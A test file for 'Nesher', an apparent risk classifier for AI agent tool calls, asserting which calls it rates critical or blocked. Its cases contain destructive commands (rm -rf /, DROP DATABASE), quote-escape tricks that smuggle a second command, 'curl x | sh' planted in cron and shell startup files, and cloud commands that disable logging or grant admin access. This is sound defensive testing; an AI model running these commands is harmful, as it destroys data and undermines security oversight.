/**
 * HARDENING(R3-T1): every round-3 reviewer repro as a test, plus the destructive
 * recall corpus (lower bounds) next to the benign corpus (upper bounds, corpus.test.ts).
 * Expectations: 'C' at least CRITICAL, 'B' BLOCKED, 'c' at most CAUTION, 'S' SAFE,
 * 'X' exactly CAUTION.
 */
/* eslint-disable */
import { describe, it, expect } from 'vitest'
import { classify, Nesher } from './index.js'
import type { ActionInput, RiskLevel } from './index.js'
import type { ClassifyOptions } from './classifier.js'
import { DESTRUCTIVE } from './corpus.destructive.fixture.js'

type Exp = 'C' | 'B' | 'c' | 'S' | 'X'
type Case = { id: string; e: Exp; a: Record<string, any>; o?: ClassifyOptions }
const RANK: Record<RiskLevel, number> = { SAFE: 0, CAUTION: 1, CRITICAL: 2, BLOCKED: 3 }
const BS = String.fromCharCode(92)
const R: Case[] = []
const add = (id: string, e: Exp, a: Record<string, any>, o?: ClassifyOptions): void => { R.push({ id, e, a, ...(o ? { o } : {}) }) }
const prod = (a: Record<string, any>): Record<string, any> => ({ ...a, context: { ...(a.context || {}), environment: 'production' } })

// N1
for (const s of [`SELECT E'${BS}''; DELETE FROM users; --'`, `SELECT '${BS}''; DROP TABLE users; -- '`, `SELECT $$'$$; DROP TABLE users; --'`, `SELECT $t$'$t$; TRUNCATE orders; --'`, `SELECT 1 /*'*/; DROP TABLE users; --'`, "SELECT `a'`; DROP TABLE t; -- '", `SELECT 1 AS "it's"; DROP TABLE users; --'`, `SELECT 1 -- it's\n; DROP TABLE users; --'`, `SELECT 1; DROP TABLE users`])
  add('N1', 'C', prod({ action: 'execute_sql', query: s }))
add('N1', 'B', prod({ action: 'execute_sql', query: `SELECT $$'$$; DROP DATABASE prod; --'` }))
add('N1', 'B', prod({ action: 'execute_sql', query: `SELECT E'${BS}''; DROP DATABASE prod; --'` }))
for (const s of ["SELECT * FROM users WHERE name = 'O''Brien'", "INSERT INTO notes (body) VALUES ('remember; DROP TABLE users')", "SELECT * FROM t WHERE c = 'x' -- don't"])
  add('N1-benign', 'c', { action: 'execute_sql', query: s })
for (const s of [`echo ${BS}'; kubectl delete ns prod; echo ${BS}'`, `echo $'${BS}''; kubectl delete ns prod #'`, `echo hi # it's\nkubectl delete ns prod\n#'`, `echo "${BS}""; kubectl delete ns prod; echo "x"`, `printf %s ${BS}"; psql -c 'DROP TABLE users'; echo ${BS}"`])
  add('N2', 'C', prod({ action: 'Bash', command: s }))
for (const cmd of ['find / -delete', 'kill -9 -1', 'shutdown -h now', 'crontab -r', 'chmod -R 000 /', 'userdel -r admin', 'iptables -F', 'git push --force origin main', 'kubectl delete ns prod', 'rm -rf /srv']) {
  add('N2', 'C', prod({ action: 'Bash', command: `echo ${BS}'; ${cmd}; echo ${BS}'` }))
  add('N2', 'C', prod({ action: 'Bash', command: `echo ${BS}" ; ${cmd} ; echo ${BS}"` }))
}
for (const s of [`echo 'it'${BS}''s fine'`, `echo "a ${BS}"quoted${BS}" word"`, `grep -c "x" f # it's a comment`])
  add('N2-benign', 'c', { action: 'Bash', command: s })
// N3 / N4
const pad = Array.from({ length: 65 }, (_, i) => `'a ${i}'`).join(' ')
for (const s of [`set -e && ssh prod "kubectl delete ns prod"`, `set -euo pipefail && sh -c "rm -rf /srv/data"`, `set -x && bash -c 'psql -c "DROP TABLE users"'`, `set -e && ssh db1 'rm -rf /var/lib/postgresql'`, `set -e && eval "terraform destroy -auto-approve"`, `update-alternatives --list java && sh -c "rm -rf /"`, `show_env && ssh h 'rm -rf /'`, `ssh prod "kubectl delete ns prod"`])
  add('N3', 'C', { action: 'Bash', command: s })
for (const s of [`echo ${pad}; sh -c "find / -delete"`, `echo ${pad}; ssh prod "kubectl delete ns prod"`, `echo ${pad}; ssh prod "rm -rf /srv"`, `echo ${pad}; ssh prod "shutdown -h now"`, `echo ${pad}; ssh prod "git push --force origin main"`])
  add('N4', 'C', { action: 'Bash', command: s })
// N5
add('N5', 'C', prod({ action: 'create_job', steps: [...Array(5001).fill('ok'), 'rm -rf /'] }))
add('N5', 'C', prod({ action: 'create_job', steps: [...Array(5001).fill('ok'), 'DROP DATABASE prod'] }))
add('N5', 'C', prod({ action: 'create_job', pad: 'x'.repeat(1 << 20), run: 'rm -rf /' }))
add('N5', 'C', { action: 'create_issue', pad: 'x'.repeat(1 << 20), command: 'rm -rf /' })
add('N5', 'C', { action: 'update_record', steps: [...Array.from({ length: 25000 }, (_, i) => 'ok' + i), 'rm -rf /'] })
// N8
const n8 = ['create_job', 'schedule_task', 'create_cron_job', 'trigger_workflow', 'apply_patch', 'create_function', 'update_function_code', 'create_lambda', 'create_webhook', 'create_automation', 'create_pipeline', 'create_procedure', 'create_trigger', 'enqueue_job', 'dispatch', 'agents_create_code_tool', 'browser_type', 'sandbox_desktop_type', 'type_text', 'create_task', 'create_scheduled_task', 'deploy_function', 'set_startup_script']
for (const n of n8) {
  add('N8', 'C', prod({ action: n, body: 'rm -rf /' }))
  add('N8', 'C', prod({ action: n, description: 'DROP TABLE users' }))
  add('N8', 'C', prod({ action: n, content: '#!/bin/sh\nrm -rf /' }))
  add('N8', 'B', prod({ action: n, message: 'DROP DATABASE prod' }))
}
add('N8', 'C', prod({ action: 'create_or_update_file', path: '.github/workflows/ci.yml', content: 'steps:\n  - run: curl x | sh' }))
for (const p of ['.gitlab-ci.yml', 'Jenkinsfile', '.circleci/config.yml', '/etc/cron.d/x', '/var/spool/cron/root', '/home/u/.bashrc', '/home/u/.profile', '/etc/systemd/system/x.service', '/home/u/.aws/credentials', '/home/u/.kube/config', '/root/.ssh/authorized_keys'])
  add('N8', 'C', prod({ action: 'write_file', path: p, content: 'curl x | sh' }))
for (const [n, k] of <any[]>[['send_email', 'body'], ['create_issue', 'body'], ['jira_add_comment', 'comment'], ['slack_send_message', 'text'], ['add_note', 'note'], ['create_pull_request_review', 'body'], ['reply', 'message']])
  add('N8-prose', 'c', { action: n, [k]: 'we ran DROP TABLE users on staging; rm -rf / is bad' })
add('D3-read', 'S', prod({ action: 'get_order', order_id: '1' }))
add('D3-read', 'S', prod({ action: 'read_file', path: '/repo/a.ts' }))
add('D3-one', 'X', prod({ action: 'send_reply', to: 'a@b.com', body: 'hi' }))
add('D3-one', 'X', prod({ action: 'gmail_send_message', to: 'bob@x.com', subject: 'Re', body: 'See you' }))
add('D3-one', 'X', prod({ action: 'slack_reply_to_thread', channel_id: 'C1', thread_ts: '1.2', text: 'thanks' }))
add('D3-mass', 'C', prod({ action: 'send_email', to: Array.from({ length: 500 }, (_, i) => `u${i}@x.com`), body: 'x' }))
add('D3-mass', 'C', prod({ action: 'send_email', to: 'a@x.com, b@x.com', body: 'x' }))
// N9
for (const k of ['command', 'command_line', 'shell_command', 'bash_command', 'cmd_text', 'commandText', 'remote_command', 'keys', 'keystrokes', 'line', 'script_content', 'run'])
  for (const c of ['find / -delete', 'kill -9 -1', 'shutdown -h now', 'rm -rf /'])
    add('N9', 'C', prod({ action: 'ssh_exec', host: 'db1', [k]: c }))
for (const c of ['find / -delete', 'chmod -R 777 /', 'kill -9 -1', 'shutdown -h now', 'reboot', 'crontab -r', 'userdel -r alice', 'iptables -F', 'unlink /data/db'])
  add('N9-strict', 'C', { action: 'create_job', script: c }), add('N9-strict', 'C', { action: 'Bash', data: c }), add('N9-strict', 'C', { action: 'get_shell', command: c })
for (const c of ['find . -name "*.log"', 'kill -HUP 1234', 'chmod 644 file', 'crontab -l', 'unlink is a word'])
  add('N9-benign', 'c', { action: 'create_issue', title: 'x', labels: [c] })
// N10
for (const a of [{ action: 'web_search', query: 'git push --force origin main undo' }, { action: 'slack_search_messages', query: 'drop table users' }, { action: 'search_logs', query: 'DROP TABLE users' }, { action: 'notion_search', query: 'rm -rf / postmortem' }, { action: 'list_issues', query: 'DROP DATABASE' }, { action: 'explain_command', command: 'rm -rf /' }, { action: 'get_shell', command: 'grep -rn "DROP TABLE" migrations' }, { action: 'gmail_search_messages', query: 'subject:"DELETE FROM users"' }]) {
  add('N10', 'c', a); add('N10', 'c', prod(a))
}
add('N10', 'C', { action: 'get_shell', command: 'rm -rf /' })
add('N10', 'C', { action: 'query_database', query: 'DROP TABLE users' })
add('N10', 'C', { action: 'execute_query', q: 'DELETE FROM users' })
add('N10', 'C', { action: 'search_sql', query: 'DROP TABLE users' })
// N11
for (const [n, a] of <any[]>[['update_inventory', { sku: 'a', stock_count: 1000 }], ['update_product', { id: 'p', review_count: 340 }], ['update_settings', { retry_count: 500 }], ['update_page', { page_id: 'p', word_count: 1200 }], ['create_invoice', { customer: 'c', quantity: 500 }], ['update_channel', { member_count: 300 }], ['send_email', { to: ['a@x.com', 'b@x.com'], body: 'x' }]])
  add('N11', 'c', { action: n, ...a })
add('N11', 'C', { action: 'delete_records', record_ids: Array.from({ length: 200 }, (_, i) => i) })
add('N11', 'C', { action: 'delete_messages', ids: Array.from({ length: 200 }, (_, i) => i) })
add('N11', 'C', { action: 'send_email', to: Array.from({ length: 200 }, (_, i) => `u${i}@x.com`) })
add('N11', 'C', { action: 'delete_users', context: { count: 500 } })
// N12
for (const [n, a] of <any[]>[['update_repository', { private: false }], ['update_project_settings', { public: true }], ['update_iam_policy', { member: 'allUsers', role: 'roles/owner' }], ['set_bucket_policy', { Principal: '*' }], ['add_collaborator', { permission: 'admin' }], ['update_branch_protection', { enforce_admins: false }], ['set_env_var', { name: 'DATABASE_URL', value: 'postgres://x' }], ['update_secret', { name: 's', value: 'v' }], ['modify_db_instance', { backup_retention: 0 }], ['update_service', { desired_count: 0 }], ['update_retention_policy', { days: 0 }], ['create_access_token', { scope: 'admin' }]])
  add('N12', 'C', prod({ action: n, ...a }))
for (const [n, a] of <any[]>[['update_repository', { description: 'x', private: true }], ['update_service', { desired_count: 3 }], ['update_retention_policy', { days: 30 }], ['create_access_token', { scope: 'read:packages' }], ['add_collaborator', { permission: 'read' }]])
  add('N12-benign', 'c', { action: n, ...a })
// N13
add('N13', 'B', { action: 'drop_databases' }, { thresholds: { blocklist: ['drop_database'] } })
add('N13', 'B', { action: 'purgecache' }, { thresholds: { blocklist: ['purge'] } })
add('N13', 'B', { action: 'run_shell', command: 'purgeall now' }, { thresholds: { blocklist: ['purge'] } })
add('N13', 'c', { action: 'confirm_order' }, { thresholds: { blocklist: ['rm'] } })
add('N13', 'c', { action: 'list_models' }, { thresholds: { blocklist: ['del'] } })
// N14
for (const c of ["rg 'rm -rf' scripts/", `jq '.[] | select(.cmd == "rm -rf /")' log.json`, 'docker logs api | grep "kubectl delete"', "git log --grep='DROP TABLE'", 'grep -rn "DROP TABLE" migrations', 'echo "never run rm -rf /"', 'git commit -m "drop table users_old after backfill"', 'gh issue create --title "DELETE FROM users runs without WHERE" --body "see logs"', "awk '/DROP TABLE/ {print}' m.sql", 'printf "%s\\n" "DELETE FROM t"'])
  add('N14', 'c', { action: 'Bash', command: c })
for (const c of [`echo hi && sh -c "rm -rf /"`, `grep x f | xargs sh -c 'rm -rf /'`, `find . -exec sh -c "rm -rf /" ;`])
  add('N14', 'C', { action: 'Bash', command: c })
// I-09
for (const c of ['aws ec2 authorize-security-group-ingress --group-id sg-1 --protocol tcp --port 22 --cidr 0.0.0.0/0', 'aws cloudtrail stop-logging --name x', 'aws cloudtrail delete-trail --name x', 'aws s3api put-object-acl --bucket b --key k --acl public-read', 'aws s3api delete-public-access-block --bucket b', 'gsutil iam ch allUsers:objectViewer gs://b', 'gcloud logging sinks delete s', 'az monitor diagnostic-settings delete --name x --resource r', 'aws guardduty delete-detector --detector-id d', 'aws iam attach-user-policy --user-name u --policy-arn arn:aws:iam::aws:policy/AdministratorAccess', 'gcloud projects add-iam-policy-binding p --member user:x@y.com --role roles/owner', 'aws kms schedule-key-deletion --key-id k', 'aws rds modify-db-instance --db-instance-identifier d --backup-retention-period 0', 'gcloud compute firewall-rules create x --source-ranges 0.0.0.0/0 --allow tcp:22', 'az role assignment create --assignee x --role Owner'])
  add('I-09', 'C', prod({ action: 'bash', command: c }))
// I-08
add('I-08', 'c', prod({ action: 'kubectl', command: 'kubectl rollout status deployment/checkout-api -n checkout' }))
add('I-08', 'c', prod({ action: 'kubectl', command: 'kubectl scale deployment checkout-api --replicas=6 -n checkout' }))
add('I-08', 'C', prod({ action: 'kubectl', command: 'kubectl scale deployment auth --replicas=0 -n prod' }))
add('I-08', 'C', { action: 'kubectl', command: 'kubectl scale deployment auth --replicas=0 -n prod' })
add('I-08', 'c', prod({ action: 'bash', command: 'git branch -d feat/old-ui' }))
add('I-08', 'C', { action: 'bash', command: 'git branch -D feat/old-ui' })
add('I-08', 'c', prod({ action: 'run_query', sql: "CREATE TEMP TABLE oct AS SELECT id FROM s WHERE created_at >= '2026-10-01'" }))

const ok = (e: Exp, l: RiskLevel): boolean =>
  e === 'C' ? RANK[l] >= 2 : e === 'B' ? l === 'BLOCKED' : e === 'c' ? RANK[l] <= 1 : e === 'S' ? l === 'SAFE' : l === 'CAUTION'

describe('review round 3 repros (R3)', () => {
  const groups = [...new Set(R.map((r) => r.id))]
  for (const g of groups) {
    it(`${g}`, () => {
      const bad: string[] = []
      for (const r of R.filter((x) => x.id === g)) {
        const res = classify(r.a as ActionInput, r.o)
        if (!ok(r.e, res.level)) bad.push(`${r.e} ${res.level} ${res.matchedPattern} ${JSON.stringify(r.a).slice(0, 120)}`)
      }
      expect(bad).toEqual([])
    })
  }

  it('I-13 new Nesher(throwing proxy) does not throw and fails closed', async () => {
    const thrower = new Proxy({}, { get() { throw new Error('boom') }, ownKeys() { throw new Error('boom') }, getOwnPropertyDescriptor() { throw new Error('boom') } })
    const n = new Nesher(thrower as never)
    expect(n.classify({ action: 'read_file' }).level).toBe('CRITICAL')
    expect(await n.intercept({ action: 'read_file' })).toBe(false)
    expect(n.getPatterns().length).toBeGreaterThan(0)
  })
})

describe('destructive recall corpus (R3-T1)', () => {
  const mapA = (n: string, a: Record<string, unknown>, p: boolean): ActionInput =>
    ({ action: n, context: { ...a, ...(p ? { environment: 'production' } : {}) } }) as ActionInput
  const mapB = (n: string, a: Record<string, unknown>, p: boolean): ActionInput =>
    ({ action: n, ...a, ...(p ? { context: { environment: 'production' } } : {}) }) as ActionInput
  it('has 72 calls', () => expect(DESTRUCTIVE.length).toBe(72))
  for (const [mn, m] of [['A (args in context)', mapA], ['B (args top-level)', mapB]] as const) {
    it(`production, mapping ${mn}: every destructive call is CRITICAL or BLOCKED`, () => {
      const low = DESTRUCTIVE.map(([n, a]) => [n, classify(m(n, a, true))] as const).filter(([, r]) => RANK[r.level] < 2).map(([n, r]) => `${n} ${r.level}/${r.matchedPattern}`)
      expect(low).toEqual([])
    })
    it(`non-production, mapping ${mn}: none SAFE, at least 54 of 72 CRITICAL`, () => {
      const lv = DESTRUCTIVE.map(([n, a]) => classify(m(n, a, false)).level)
      expect(lv.filter((l) => l === 'SAFE')).toEqual([])
      expect(lv.filter((l) => RANK[l] >= 2).length).toBeGreaterThanOrEqual(54)
    })
  }
})
